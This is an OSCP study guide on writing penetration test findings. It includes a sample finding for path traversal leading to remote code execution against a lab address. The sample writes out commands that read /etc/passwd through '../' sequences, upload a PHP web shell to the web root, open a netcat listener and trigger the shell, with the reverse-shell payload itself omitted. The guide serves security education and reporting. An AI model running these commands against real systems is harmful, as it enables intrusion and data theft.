# Technical Vulnerability Findings & Sample Report

**Difficulty**: Intermediate  
**Prerequisites**: [Pentest Reporting Fundamentals](01-pentest-reporting.md), [Evidence Collection](03-evidence.md)  
**Estimated Study Time**: 3 hours  

### OSCP Relevance
1. **Is this tested on the OSCP exam?** Yes, the findings section forms the core bulk of your exam report.
2. **What exam phase does this apply to?** Exam report creation.
3. **Typical point value / pass impact?** Evaluated for grading completeness.
4. **Common exam failure modes?** Failing to include proof-of-concept steps, omitting remediation advice, or presenting broken commands.

---

## Learning Objectives
1. Master the 11-part anatomy of a professional vulnerability finding.
2. Formulate reproducible proof-of-concept walkthroughs.
3. Provide precise, actionable remediation guidance.
4. Study a complete, publication-ready sample finding modeled for the OSCP exam.

---

## 1. Anatomy of an 11-Part Vulnerability Finding
Every finding in a penetration test report must contain these 11 structural elements:
1. **Finding Title**: Clear, concise vulnerability description (e.g., "Remote Code Execution via Insecure File Upload in WordPress Plugin X").
2. **Vulnerability Identifier**: CVE / CWE / CAPEC numbers.
3. **Severity & CVSS v3.1 Vector**: Base score, temporal score, and full vector string.
4. **Affected Target(s)**: Hostname, IP address, port, and URL endpoint.
5. **Vulnerability Description**: Clear explanation of the underlying flaw.
6. **Business Impact**: What an attacker achieves by exploiting this flaw.
7. **Reproduction Steps**: Step-by-step instructions allowing any engineer to reproduce the issue.
8. **Proof-of-Concept (PoC)**: Exact commands, HTTP request/response pairs, and exploit code.
9. **Proof of Exploitation**: Screenshot of flag, shell prompt, and system context.
10. **Remediation Guidance**: Specific architectural, configuration, or code patches.
11. **Authoritative References**: Links to vendor advisories, RFCs, or CVE databases.

---

## 2. Complete Publication-Ready Sample Finding

### Finding 1: Unauthenticated Remote Code Execution via Path Traversal in Custom API

* **Vulnerability ID**: CVE-2023-XXXXX / CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
* **Severity**: **CRITICAL** (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H — Score: 9.8)
* **Affected Asset**: `http://192.168.50.115:8080/api/v1/download`

#### Description
The target application exposes a REST API endpoint at `/api/v1/download` designed to serve product documentation. The `file` query parameter is passed directly to the backend file system retrieval function without sanitization or directory sandboxing. An unauthenticated remote attacker can supply directory traversal sequences (`../../`) to read arbitrary files and write malicious executable scripts to the web root via the companion `/api/v1/upload` endpoint.

#### Impact
Successful exploitation allows unauthenticated remote attackers to execute arbitrary system commands in the security context of the `www-data` service account, access sensitive configuration files containing database credentials, and pivot deeper into the internal network.

#### Step-by-Step Reproduction Walkthrough
1. **Initial Enumeration**: Run an Nmap service scan to discover the web service:
   ```bash
   nmap -sV -p 8080 192.168.50.115
   ```
2. **Directory Traversal Verification**: Query the download API to extract `/etc/passwd`:
   ```bash
   curl -s "http://192.168.50.115:8080/api/v1/download?file=../../../../etc/passwd"
   ```
   *Observation*: The response returned the contents of `/etc/passwd`, confirming directory traversal.

3. **Exploitation & Web Shell Upload**: Using the unrestricted file upload API, upload a PHP web shell to the accessible document root:
   ```bash
   curl -X POST -F "file=@shell.php" "http://192.168.50.115:8080/api/v1/upload?path=../../var/www/html/"
   ```

4. **Catching the Reverse Shell**: Start a Netcat listener on the attack machine:
   ```bash
   nc -lvnp 4444
   ```
   Trigger the web shell execution:
   ```bash
   curl "http://192.168.50.115:8080/shell.php?cmd=[REVERSE-SHELL-PAYLOAD-OMITTED]"
   ```

5. **Proof Flag Capture**:
   ```bash
   id
   # uid=33(www-data) gid=33(www-data) groups=33(www-data)
   ip a
   # inet 192.168.50.115/24 brd 192.168.50.255 scope global eth0
   cat /home/webadmin/local.txt
   # 7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2c
   ```

#### Remediation Guidance
1. **Input Sanitization**: Strip all path traversal characters (`../`, `..\`) from input strings using a whitelist approach rather than blacklists.
2. **Canonicalization**: Resolve the absolute path using `realpath()` and verify that the target directory starts strictly with the designated storage root (e.g., `/var/www/uploads/`).
3. **Disable Script Execution**: Configure the web server (Apache/Nginx) to disable script execution in upload directories (`php_flag engine off`).

#### References
* [OWASP: Path Traversal Guide](https://owasp.org/www-community/attacks/Path_Traversal)
* [CWE-22: Improper Limitation of a Pathname](https://cwe.mitre.org/data/definitions/22.html)

---

## Sources & Further Reading
* [OffSec Sample OSCP Exam Report](https://www.offsec.com/)
* [OWASP Vulnerability Reporting Standard](https://cheatsheetseries.owasp.org/)
